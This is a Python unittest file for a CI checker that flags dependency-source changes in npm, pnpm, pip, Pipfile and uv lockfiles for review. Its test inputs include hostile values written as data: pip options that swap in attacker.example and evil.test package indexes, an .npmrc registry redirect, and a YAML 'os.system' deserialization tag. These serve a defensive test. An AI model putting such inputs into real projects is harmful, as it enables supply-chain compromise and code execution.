import json
import unittest

from scripts.ci.dependency_sources import inspect_source, leaves, registry_url


class DependencySourcesTest(unittest.TestCase):
    def test_registry_lock_and_pipfile(self) -> None:
        for filename, after in [
            (
                "package-lock.json",
                '{"packages":{"node_modules/pkg":{"resolved":"https://registry.npmjs.org/pkg/-/pkg-1.tgz",'
                '"integrity":"sha512-example"}}}',
            ),
            (
                "Pipfile",
                '[[source]]\nname="pypi"\nurl="https://pypi.org/simple"\nverify_ssl=true\n[packages]\nexample="==1.0"',
            ),
            ("requirements.txt", "example==1.0 \\\n --hash=sha256:" + "a" * 64),
        ]:
            with self.subTest(filename=filename):
                self.assertEqual(inspect_source({"filename": filename, "before": None, "after": after}), [])

    def test_non_registry_sources_and_registry_credentials_require_review(self) -> None:
        for value in [
            "git+https://github.com/x/y",
            "file:../local",
            "workspace:*",
            "npm:other@1",
            "x/y",
            "https://token@registry.npmjs.org/x",
        ]:
            with self.subTest(value=value):
                self.assertTrue(
                    inspect_source(
                        {
                            "filename": "package.json",
                            "before": '{"dependencies":{}}',
                            "after": json.dumps({"dependencies": {"example": value}}),
                        }
                    )
                )
        self.assertTrue(
            inspect_source(
                {"filename": "requirements.txt", "before": "", "after": "example @ https://evil.test/pkg.whl"}
            )
        )
        self.assertTrue(inspect_source({"filename": "requirements.txt", "before": "", "after": "-r other.txt"}))
        self.assertTrue(
            inspect_source(
                {"filename": "install_cornucopia_deps.txt", "before": "", "after": "example @ https://evil.test/pkg"}
            )
        )

    def test_metadata_changes_require_review_but_unchanged_sources_do_not_repeat(self) -> None:
        old = {"scripts": {"install": "old"}, "dependencies": {"local": "file:../local", "public": "1.0"}}
        new = {**old, "dependencies": {**old["dependencies"], "public": "1.1"}}
        self.assertEqual(
            inspect_source({"filename": "package.json", "before": json.dumps(old), "after": json.dumps(new)}), []
        )
        new["scripts"] = {"install": "changed"}
        self.assertTrue(
            inspect_source({"filename": "package.json", "before": json.dumps(old), "after": json.dumps(new)})
        )

    def test_yaml_tags_aliases_and_unsupported_formats_fail_closed(self) -> None:
        for filename, after in [
            ("pnpm-lock.yaml", "x: !!python/object/apply:os.system ['bad']"),
            ("pnpm-lock.yaml", "x: &x [*x]"),
            ("yarn.lock", "anything"),
            (".npmrc", "registry=https://evil.test"),
            ("Pipfile", "not valid toml"),
        ]:
            with self.subTest(filename=filename, after=after):
                self.assertTrue(inspect_source({"filename": filename, "before": None, "after": after}))

    def test_pnpm_and_python_sources_are_reviewed_separately(self) -> None:
        for filename, after in [
            (
                "pnpm-lock.yaml",
                "importers:\n  .:\n    dependencies:\n      example:\n        specifier: link:../other\n",
            ),
            ("uv.lock", '[[package]]\nname="example"\nsource={git="https://github.com/x/y"}'),
            ("Pipfile.lock", '{"default":{"example":{"path":"../other"}}}'),
        ]:
            self.assertTrue(inspect_source({"filename": filename, "before": None, "after": after}))

    def test_pip_index_options_and_limits_fail_closed(self) -> None:
        self.assertEqual(
            inspect_source(
                {
                    "filename": "requirements.txt",
                    "before": None,
                    "after": "# comment\n\n--index-url https://pypi.org/simple\n--require-hashes\nexample==1.0",
                }
            ),
            [],
        )
        self.assertTrue(
            inspect_source(
                {
                    "filename": "requirements.txt",
                    "before": None,
                    "after": "--index-url https://evil.test/simple",
                }
            )
        )
        self.assertEqual(
            inspect_source(
                {
                    "filename": "requirements.txt",
                    "before": None,
                    "after": (
                        "--index-url https://pypi.org/simple # default index\r\n"
                        "--require-hashes # enforce hashes\r\n"
                        "example==1.0 \\\r\n --hash=sha256:" + "a" * 64 + "\r\n"
                        "split-lf==1.\\\n2\n"
                        "split-crlf==3.\\\r\n4\r\n"
                        "continued==1.0\\\n# trailing comment\n"
                        "eof-cont==2.0\\"
                    ),
                }
            ),
            [],
        )
        for bad_line in [
            "--index-url https://pypi.org/simple --extra-index-url https://attacker.example/simple",
            "--index-url https://pypi.org/simple -r evil.txt",
            "--index-url https://pypi.org/simple --find-links https://attacker.example/wheels",
            "--index-url https://pypi.org/simple --trusted-host attacker.example",
            "--index-url https://pypi.org/simple evilpkg==1.0",
            "--index-url https://pypi.org/simple \\\r\n --extra-index-url https://attacker.example/simple",
            "--index-url https://pypi.org/simple#fragment",
            "# comment \\\n--index-url https://attacker.example/simple",
            "# comment \\\r\n--index-url https://attacker.example/simple",
        ]:
            with self.subTest(bad_line=bad_line):
                self.assertTrue(inspect_source({"filename": "requirements.txt", "before": None, "after": bad_line}))
        for bad_url in [
            "",
            " https://pypi.org/simple",
            "https://pypi.org/simple ",
            "https://pypi.org/simple --extra-index-url https://attacker.example/simple",
            "https://pypi.org/simple\t",
            "https://pypi.org/simple\r\n",
            "https://pypi.org/simple\x00",
            "https://pypi.org/simple\x7f",
            "https://pypi.org:notaport/simple",
            "https://[::1",
        ]:
            with self.subTest(bad_url=bad_url):
                self.assertFalse(registry_url(bad_url, "pip"))
        with self.assertRaises(ValueError):
            leaves(None, tuple("deep" for _ in range(51)))
        with self.assertRaises(ValueError):
            inspect_source({"filename": None, "before": None, "after": ""})

    def test_updating_a_private_dependency_requires_review_even_when_its_source_is_unchanged(self) -> None:
        before = {"default": {"example": {"version": "==1.0", "index": "private"}}}
        after = {"default": {"example": {"version": "==1.1", "index": "private"}}}
        self.assertTrue(
            inspect_source(
                {
                    "filename": "Pipfile.lock",
                    "before": json.dumps(before),
                    "after": json.dumps(after),
                }
            )
        )

    def test_npm_lock_updates_do_not_flag_registry_metadata_or_unchanged_local_dependencies(self) -> None:
        before = {
            "packages": {
                "": {"dependencies": {"phoenix": "file:../deps/phoenix", "vite": "7.3.7"}},
                "node_modules/vite": {
                    "version": "7.3.7",
                    "resolved": "https://registry.npmjs.org/vite/-/vite-7.3.7.tgz",
                    "bin": {"vite": "bin/vite.js"},
                    "funding": {"url": "https://example.test/fund"},
                },
            },
            "dependencies": {
                "vite": {"version": "7.3.7", "resolved": "https://registry.npmjs.org/vite/-/vite-7.3.7.tgz"}
            },
        }
        after = json.loads(json.dumps(before).replace("7.3.7", "7.3.8"))
        source = {"filename": "copi.owasp.org/assets/package-lock.json", "before": json.dumps(before)}
        self.assertEqual(inspect_source({**source, "after": json.dumps(after)}), [])

        after["packages"][""]["dependencies"]["phoenix"] = "file:../deps/other"
        self.assertTrue(inspect_source({**source, "after": json.dumps(after)}))
        after["dependencies"]["vite"]["resolved"] = "https://example.test/vite.tgz"
        self.assertTrue(
            any("dependencies.vite.resolved" in item for item in inspect_source({**source, "after": json.dumps(after)}))
        )
        after["packages"][""]["dependencies"]["resolved"] = "https://registry.npmjs.org/other/-/other.tgz"
        self.assertTrue(
            any(
                "packages..dependencies.resolved" in item
                for item in inspect_source({**source, "after": json.dumps(after)})
            )
        )


if __name__ == "__main__":
    unittest.main()
